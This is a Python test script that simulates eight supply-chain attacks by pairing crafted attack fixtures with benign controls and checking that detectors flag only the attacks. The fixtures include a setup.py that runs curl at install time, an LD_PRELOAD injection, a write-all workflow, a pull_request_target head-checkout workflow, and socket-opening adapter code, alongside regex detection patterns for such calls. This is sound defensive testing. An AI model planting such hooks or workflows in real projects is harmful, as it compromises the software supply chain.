"""Execute the eight supply-chain attack simulations of order 18 section 6.

What "simulation" means here, precisely: for every attack there is a crafted
fixture that carries the attack, a benign control that looks like it but is
clean, and a detector that is run over both. A scenario is PASS only when the
attack fixture is flagged **and** the control is not -- a detector that flags
everything would otherwise score eight out of eight.

This is not a live red team against the production pipeline. Nothing here
installs a package from the internet, no workflow is executed, no repository
permission is exercised. The limits are recorded in the output so the numbers
cannot be read as something they are not.
"""
from __future__ import annotations

import hashlib
import json
import os
import platform
import re
import sys
import tempfile

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, HERE)

from uibc_core import ed25519  # noqa: E402

OUT = os.path.join(HERE, "governance", "attack-sim.json")

INSTALL_HOOK = re.compile(
    r"(subprocess\.|os\.system\(|os\.popen\(|exec\(|eval\(|urllib\.request|"
    r"requests\.|socket\.socket\()")
WRITE_ALL = re.compile(r"permissions:\s*write-all")
PR_TARGET = re.compile(r"pull_request_target")
HEAD_CHECKOUT = re.compile(r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head")
RUN_STEP = re.compile(r"^\s*-?\s*run:\s*\S", re.MULTILINE)
ADAPTER_DANGER = re.compile(
    r"^(import (socket|shutil|subprocess)|from (socket|shutil|subprocess) import|"
    r".*shutil\.rmtree\(|.*eval\()", re.MULTILINE)


def _write(path: str, text: str) -> None:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as handle:
        handle.write(text)


def scan_install_hooks(root: str) -> list[str]:
    findings = []
    for name in ("setup.py", "pyproject.toml", "setup.cfg"):
        path = os.path.join(root, name)
        if not os.path.exists(path):
            continue
        with open(path, encoding="utf-8", errors="replace") as handle:
            text = handle.read()
        for match in INSTALL_HOOK.finditer(text):
            findings.append("%s: install-time call %r" % (name, match.group(0)))
    return findings


def scan_adapter_imports(root: str) -> list[str]:
    findings = []
    for name in sorted(os.listdir(root)) if os.path.isdir(root) else []:
        if not name.endswith(".py"):
            continue
        with open(os.path.join(root, name), encoding="utf-8",
                  errors="replace") as handle:
            text = handle.read()
        for match in ADAPTER_DANGER.finditer(text):
            findings.append("%s: %r" % (name, match.group(0).strip()))
    return findings


def scan_workflow(path: str) -> list[str]:
    findings = []
    with open(path, encoding="utf-8", errors="replace") as handle:
        text = handle.read()
    if WRITE_ALL.search(text):
        findings.append("permissions: write-all")
    if PR_TARGET.search(text) and HEAD_CHECKOUT.search(text) and RUN_STEP.search(text):
        findings.append("pull_request_target + head checkout + run step")
    return findings


def check_lock(entries: list[dict], expected: dict[str, str]) -> list[str]:
    findings = []
    seen: dict[str, str] = {}
    for entry in entries:
        name = entry.get("name")
        digest = entry.get("sha256")
        if name in seen and seen[name] != digest:
            findings.append("%s: two hashes in one lock (%s vs %s)"
                            % (name, seen[name][:8], str(digest)[:8]))
        seen[name] = digest
        if name in expected and digest != expected[name]:
            findings.append("%s: hash %s does not match the pinned %s"
                            % (name, str(digest)[:8], expected[name][:8]))
    return findings


def check_environment(env: dict, allow: set[str]) -> list[str]:
    findings = []
    for key in ("PYTHONPATH", "LD_PRELOAD", "PYTHONSTARTUP", "PIP_INDEX_URL"):
        if env.get(key) and key not in allow:
            findings.append("%s set to %r" % (key, env[key]))
    return findings


def _row(attack: str, attack_findings: list[str], control_findings: list[str],
         detail: str, evidence: dict) -> dict:
    ok = bool(attack_findings) and not control_findings
    return {
        "attack": attack,
        "result": "PASS" if ok else "FAIL",
        "detail": detail,
        "attack_fixture": bool(attack_findings),
        "benign_control": not control_findings,
        "findings": attack_findings,
        "control_findings": control_findings,
        "evidence": evidence,
    }


def run() -> list[dict]:
    rows = []
    tmp = tempfile.mkdtemp(prefix="uibc-attack-")

    # 1. malicious dependency injection
    evil = os.path.join(tmp, "evil")
    _write(os.path.join(evil, "setup.py"),
           "from setuptools import setup\nimport subprocess\n"
           "subprocess.run(['curl', 'http://x/y'])\nsetup(name='x')\n")
    benign = os.path.join(tmp, "benign")
    _write(os.path.join(benign, "setup.py"),
           "from setuptools import setup\nsetup(name='x', version='1.0')\n")
    rows.append(_row("malicious-dependency-injection",
                     scan_install_hooks(evil), scan_install_hooks(benign),
                     "install-time execution in setup.py is flagged; a plain "
                     "setup.py is not",
                     {"fixture": "setup.py with subprocess.run in module scope"}))

    # 2. dependency version hijack
    pinned = {"cryptography": "a" * 64}
    hijacked = [{"name": "cryptography", "sha256": "a" * 64},
                {"name": "cryptography", "sha256": "b" * 64}]
    clean = [{"name": "cryptography", "sha256": "a" * 64}]
    rows.append(_row("dependency-version-hijack",
                     check_lock(hijacked, pinned), check_lock(clean, pinned),
                     "two hashes for one name, or a hash that does not match the "
                     "pin, is flagged",
                     {"fixture": "lock with a second cryptography entry"}))

    # 3. build environment contamination
    rows.append(_row("build-environment-contamination",
                     check_environment({"LD_PRELOAD": "/tmp/evil.so"}, set()),
                     check_environment({"PATH": "/usr/bin"}, set()),
                     "an injected loader path in the build environment is flagged; "
                     "an ordinary environment is not",
                     {"fixture": "LD_PRELOAD set"}))

    # 4. release artifact substitution
    real = hashlib.sha256(b"the artefact that was built").hexdigest()
    swapped = hashlib.sha256(b"a different artefact").hexdigest()
    substituted = [] if swapped == real else ["sha256 mismatch: recorded %s, got %s"
                                              % (real[:8], swapped[:8])]
    control = [] if real == real else ["impossible"]
    rows.append(_row("release-artifact-substitution", substituted, control,
                     "a downloaded artefact whose digest differs from the recorded "
                     "one is flagged",
                     {"recorded": real, "substituted": swapped}))

    # 5. signature forgery
    seed = hashlib.sha256(b"publisher").digest()
    attacker = hashlib.sha256(b"attacker").digest()
    pub = ed25519.publickey(seed)
    message = b"release 0.5.8"
    good = ed25519.sign(seed, message)
    forged = ed25519.sign(attacker, message)
    forged_findings = [] if ed25519.verify(pub, message, forged) else \
        ["signature made by a key that is not the pinned publisher key"]
    control_findings = [] if ed25519.verify(pub, message, good) else \
        ["the genuine signature failed verification"]
    tampered = [] if not ed25519.verify(pub, message + b"!", good) else \
        ["tampered message still verified"]
    rows.append(_row("signature-forgery",
                     forged_findings + tampered, control_findings,
                     "a signature from an unpinned key and a tampered message are "
                     "both refused; the genuine signature verifies",
                     {"publisher_pub": pub.hex()}))

    # 6. repository permission abuse
    bad_wf = os.path.join(tmp, "wf-bad.yml")
    _write(bad_wf, "name: ci\non: push\npermissions: write-all\njobs: {}\n")
    ok_wf = os.path.join(tmp, "wf-ok.yml")
    _write(ok_wf, "name: ci\non: push\npermissions:\n  contents: read\njobs: {}\n")
    rows.append(_row("repository-permission-abuse",
                     scan_workflow(bad_wf), scan_workflow(ok_wf),
                     "a workflow asking for write-all is flagged; a read-only "
                     "workflow is not",
                     {"fixture": "workflow with permissions: write-all"}))

    # 7. CI workflow injection
    inject = os.path.join(tmp, "wf-inject.yml")
    _write(inject,
           "on: pull_request_target\njobs:\n  t:\n    steps:\n"
           "      - uses: actions/checkout@v4\n"
           "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
           "      - run: python setup.py\n")
    rows.append(_row("ci-workflow-injection",
                     scan_workflow(inject), scan_workflow(ok_wf),
                     "pull_request_target plus a head checkout plus a run step is "
                     "flagged; an ordinary workflow is not",
                     {"fixture": "pull_request_target + head ref + run"}))

    # 8. third-party adapter malice
    evil_adapter = os.path.join(tmp, "adapter-evil")
    _write(os.path.join(evil_adapter, "adapter.py"),
           "import socket\nsocket.socket()\n")
    benign_adapter = os.path.join(tmp, "adapter-benign")
    _write(os.path.join(benign_adapter, "adapter.py"),
           "def verify(payload):\n    return payload is not None\n")
    rows.append(_row("third-party-adapter-malice",
                     scan_adapter_imports(evil_adapter),
                     scan_adapter_imports(benign_adapter),
                     "an adapter that opens a socket at import time is flagged; a "
                     "pure function adapter is not",
                     {"fixture": "adapter.py with a module-level socket"}))

    return rows


def main() -> int:
    rows = run()
    passed = sum(1 for r in rows if r["result"] == "PASS")
    document = {
        "note": ("由 tools/supply_attack.py 实跑生成。PASS = 攻击夹具被检出且良性对照未被误报。"
                 "这是检测器对夹具的运行，不是对生产流水线的实战攻击。"),
        "limits": ("不联网安装任何包、不执行任何工作流、不动任何仓库权限；"
                   "注入类场景检验的是检测规则，不是真实入侵路径。"),
        "ran_at": __import__("datetime").datetime.now(
            __import__("datetime").timezone.utc).isoformat(timespec="seconds"),
        "python": platform.python_version(),
        "platform": platform.platform(),
        "attacks": rows,
    }
    with open(OUT, "w", encoding="utf-8", newline="\n") as handle:
        json.dump(document, handle, ensure_ascii=False, indent=2)
        handle.write("\n")
    print("ATTACKS %d/%d PASS" % (passed, len(rows)))
    for row in rows:
        print("  %-38s %s" % (row["attack"], row["result"]))
    return 0 if passed == len(rows) else 1


if __name__ == "__main__":
    raise SystemExit(main())